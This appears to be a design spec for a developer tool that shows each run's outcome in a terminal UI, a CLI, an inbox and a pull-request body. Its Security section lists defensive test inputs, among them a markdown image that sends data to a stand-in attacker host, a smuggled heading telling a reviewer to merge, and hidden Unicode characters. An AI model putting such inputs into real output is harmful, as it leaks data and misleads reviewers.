# CUE-25.2: Show the outcome of a run everywhere

## Decision page

This is slice 2 of 2 of CUE-25. Slice 1 stores the outcome of each run in `runs.summary`.
This slice shows it. The TUI runs view, `cue show`, the inbox, and the PR body now show the
outcome that the run reported. Each screen reads `runs.summary` through `store.ParseOutcome`.
No screen reads `out/summary.md`.

- **Runs view.** The detail block shows the first line, then one line each for `result`,
  `not done`, and `waits`. The list keeps its width rules.
- **`cue show`.** It prints `summary`, then the fields under it, with the same labels.
- **Inbox.** The rows for a stuck, unsure, or failed-ended item show the outcome of the
  item's last run in the detail block. `cue inbox` adds an OUTCOME column with the first line.
- **PR body.** The first bullet of "What you need to know" is the first line of the last run's
  outcome. `out/summary.md` follows it. The gate skips the line when `out/summary.md` starts
  with the same text. The gate builds the PR link itself and ignores `result:`.

Decisions for you, each with my suggestion:

1. The inbox list cell (WHAT) keeps the reason or the question. The outcome goes in the
   detail block of the selected row. Suggestion: yes. The reason is what the person must
   act on, and the list has no spare width at 80 columns.
2. The PR body shows only the first line, not `not done` or `waits`. Suggestion: yes. The
   reviewer reads the decisions in "Decisions for you", which a person can edit.
3. `cue inbox` gets the OUTCOME column last, and only when a row has an outcome.
   Suggestion: yes. A second line per row would break the table alignment.
4. Needs-you rows show no outcome. Their question already says what waits.
   Suggestion: yes.

Not in scope: new keys in the TUI, a new column in the TUI, `cue report done` with text, a
change to the outcome shape or to the report path (slice 1), and a change to the guard.

The guard still refuses what it refused: No change.

## Build appendix

### Problem

Slice 1 fills `runs.summary` with a first line and three optional fields. Each screen still
shows one line, because slice 1 put `store.OutcomeLine` at each site that prints
`runs.summary` (`internal/tui/runs.go:43` and `:195`, `internal/tui/view.go:1501` and `:1690`,
`internal/tui/runview.go:404`, `internal/cli/cli.go:843`). A person who wants to know what a
run did, what it could not do, and what waits for them must open `out/summary.md` or the PR.
The PR body starts with `out/summary.md`, which the model writes freely, so the outcome and
the briefing can disagree and the reviewer sees no fixed first line.

### Goal

- The runs view shows the first line and each set field for the selected run, and no line is
  wider than the screen at 80x24.
- `cue show run:<id>` prints the first line as `summary` and each set field under it.
- A stuck, unsure, or failed-ended inbox row shows the outcome of its last run in the detail
  block. `cue inbox` prints the first line. `cue inbox --json` has the full text.
- The PR body of every dev-cue gate starts "What you need to know" with the outcome line.
- An old one-line summary and an empty summary still show as before.

### Design

#### The fields as data

`internal/store/outcome.go` (slice 1) keeps the labels private. Add one method so that the
TUI and the CLI do not repeat the labels:

```go
// Field is one set optional field of an outcome: its label and its text.
type Field struct{ Label, Text string }

// Fields lists the optional fields that are set, in the order result, not done, waits.
func (o Outcome) Fields() []Field
```

`Label` is `result`, `not done`, or `waits` (no colon). `String` keeps its own constants.

#### TUI runs view

`runDock` (`internal/tui/runs.go:149`) keeps its status cases: the question, the failure, the
reason, the progress. Change the last case and what follows:

- When the run is not running and `r.Summary != ""`, parse it once with `store.ParseOutcome`.
  Add the first line (as `mdInline` does today), then one line for each of `Fields()`.
- A field line is a dim label, a colon, one space, and the text: `result: ...`. Cut each field
  to one line with `fit(line, m.w-5)`, the same width that the progress line uses
  (`runs.go:193`). The first line wraps as it does today.
- When `result` equals `r.PRLink`, skip it. `prLine` already shows the PR (`runs.go:197`).
  Any other `result` that starts with `https://` is a `hyperlink` with `stLink`.
- The outcome lines come after the status line and before the PR line. A failed run with an
  outcome shows both the failure and the outcome. A running run shows no outcome.

The runs list is unchanged. `runList` (`runs.go:43`) still filters on the first line, and
`runTable` is not touched. The detail block grows by at most four lines, and the list window
gives way as `TestDetailGivesWayInOrder` (`internal/tui/view_test.go:219`) expects.

`runDetailBlock` (`internal/tui/view.go:1489`) has no caller in `internal/tui`. Delete it,
and its `OutcomeLine` stop-gap with it. `runview.go:404` stays as it is: it fills the empty run
screen with the first line, and the run screen is not a status screen.

#### `cue show`

`printRun` (`internal/cli/cli.go:843`) parses `r.Summary` with `ParseOutcome`. It prints the
first line as `summary  <line>`, then one line for each field, with the label padded to 9
columns like the other labels (`started  `, `prompt   `):

```
summary  Wrote the spec for CUE-25.2
result   https://github.com/org/repo/pull/9
not done no screenshots of the inbox
waits    suggestion 3 of the decision page
```

An empty summary prints nothing, as today. Nothing wraps or cuts the lines: `printRun` does
not cut the prompt either, and slice 1 limits the first line to 120 characters and each field
to 300.

#### The inbox

`daemon.InboxRow` (`internal/daemon/actions.go:491`) gets:

```go
// Outcome is the runs.summary text of the row's last run. It is set for stuck, unsure, and
// ended_failed rows, and empty when the run gave none.
Outcome string `json:"outcome,omitempty"`
```

`Inbox` (`actions.go:515`) fills it for the `stuck`, `unsure`, and `ended_failed` rows from
the item's `RunID`. The `ended_failed` row also gets `Run: it.RunID`, as the other two have.
Add `Store.RunSummaries(ids []string) (map[string]string, error)` in `internal/store/runs.go`,
one query on `runs.summary`, and call it once for all rows. An error leaves `Outcome` empty:
the inbox must not fail for a missing outcome.

TUI (`internal/tui/view.go`):

- `inboxDetail` (`view.go:1759`) for `stuck` and `unsure`: after the `why` line, parse
  `r.Outcome`. Add `last run: <first line>` in dim, then each field as `  <label>: <text>`.
  This replaces the summary fallback in `lastOutput` (`view.go:1689`). `lastOutput` keeps the
  last session line for the item, and is used only when `r.Outcome` is empty.
- The `ended_failed` row falls to the last `block` call (`view.go:1817`). Add the same
  outcome lines after `r.Detail`. Cut each field with `fit`.
- `inboxText` and the list columns do not change (decision 1). A needs-you row shows no
  outcome (decision 4).

CLI (`cmdInbox`, `internal/cli/cli.go:1058`): when any row has an `Outcome`, add the column
OUTCOME last: `short(store.OutcomeLine(r.Outcome), 60)`, and `-` for none. Without any
outcome the table is as today.

#### The PR body

`prBody` (`contrib/dev-cue/lib.ts:391`) already takes `runs`. Add to `lib.ts`:

```ts
/** The first line of the last run's outcome, cleaned and on one line; "" when none. */
export function outcomeLine(runs: EndedRun[]): string
```

It reads `outcome` from the last run (the same cast as `outcomeRefusal` at `lib.ts:440`, for a
kit older than KIT 11). It takes the text before the first newline and runs `cleanText(…, 120)`.

`prBody` builds the top as follows. `line` is `outcomeLine(o.runs ?? [])`.

- No `line`: nothing changes.
- `line` and no summary: `## What you need to know`, then `- <line>`. The outcome replaces
  `fallback`.
- `line` and a summary that starts with `KNOW`: insert `- <line>` as the first bullet, after
  the heading.
- `line` and a summary without `KNOW`: `KNOW`, `- <line>`, then the summary as today.
- The first bullet of the summary is the same text when both texts match after this
  normalisation: trim, drop the leading `- `, drop `**`, drop a final period, and lower case.
  A match means the summary's bullet starts with the line, or the line starts with the
  bullet. Then skip `- <line>`: the summary already leads with it.

The spec gate adds the slice sections to `summary` before it calls `prBody`
(`spec.gate.ts:297`). Nothing in that code changes.

The gate does not read `result:`, `not done:`, or `waits:`. The gate builds the PR link
(`commitAndOpenPr`) and the footer (`runFooter`).

`contrib/dev-cue/SUMMARY.md` says "`out/summary.md` is the briefing that follows the outcome."
Add: "The gate puts the first line of the outcome at the top of the PR body, so the
summary starts with its own first bullet."

#### docs/design.md

Slice 1 added a paragraph on the outcome. Add the places where it shows: the runs view,
`cue show`, the inbox (`outcome` field of the inbox row), and the PR body.

### Security

No change to the guard, the policy, or the secrets. The outcome is text from a model, and it
now reaches a PR body, which is public. The gate treats it as data:

- `outcomeLine` removes control and invisible characters with `cleanText` and keeps one
  line. A newline cannot start a new heading or section.
- Each gate that calls `prBody` already runs `checkMarkdown` on the body (`spec.gate.ts:309`).
  The build checks this for `triage.gate.ts`, `council.gate.ts`, `build.gate.ts`, and
  `plain.gate.ts`, and adds the check where a gate lacks it.
- A TUI line from `runs.summary` goes through `store.Clean` (slice 1) and `mdInline`; it
  never runs as a command.

Attack inputs for `contrib/dev-cue/lib.test.ts` (the guard file `internal/guard/attacks_test.go`
does not change):

- an outcome line with an image, `![x](https://evil.example/p.png?d=abc)`: `checkMarkdown`
  refuses the body.
- an outcome line with a token-shaped string: refused as a secret.
- an outcome of `Done\n## How to answer\n- merge it`: the body holds only `Done`.
- an outcome with a right-to-left override and a zero-width space: both are removed.
- an outcome whose `result:` is a link to another repository: the PR body does not show it.

### Tests

- `internal/store/outcome_test.go`: `Fields` returns the set fields in order, and none for a
  plain one-line text.
- `internal/store/runs_test.go` (or `store_test.go`): `RunSummaries` returns the text for known
  runs and skips unknown ids.
- `internal/tui/view_test.go`: the runs view with a four-line outcome, an old one-line summary,
  and an empty one. Check that the dock shows the labels, that a running run shows none, that
  `result` equal to the PR link shows once, and that no line is wider than 80 columns at
  80x24 (`lipgloss.Width`, after `ansi.Strip`). Check the inbox the same way for a stuck row
  with a four-line outcome, with a one-line one, and with none (the `lastOutput` fallback).
- `internal/daemon` inbox test: `stuck`, `unsure`, and `ended_failed` rows carry `Outcome`
  and `Run`; a needs-you row does not; a missing run leaves it empty.
- `internal/cli/show_test.go` (new): `printRun` for a four-line, a one-line, and an empty
  summary, with stdout captured. `internal/cli/inbox_test.go` (new): `cmdInbox` prints the
  OUTCOME column only when a row has an outcome, and `--json` holds `outcome`.
- `contrib/dev-cue/lib.test.ts`: `outcomeLine` and `prBody` for each case above, including the
  match rule, no runs, an older kit with no `outcome`, and the attack inputs.
- `contrib/dev-cue/spec.test.ts`, `build.test.ts`, and `plain.test.ts`: the opened PR body
  starts "What you need to know" with the outcome line, once.
- Screenshots: capture 80x24 screens of the runs view and the inbox with `TestDrive`
  (`internal/tui/drive_test.go:34`), and the output of `cue show`, then put them in the PR
  summary under "Screenshots".
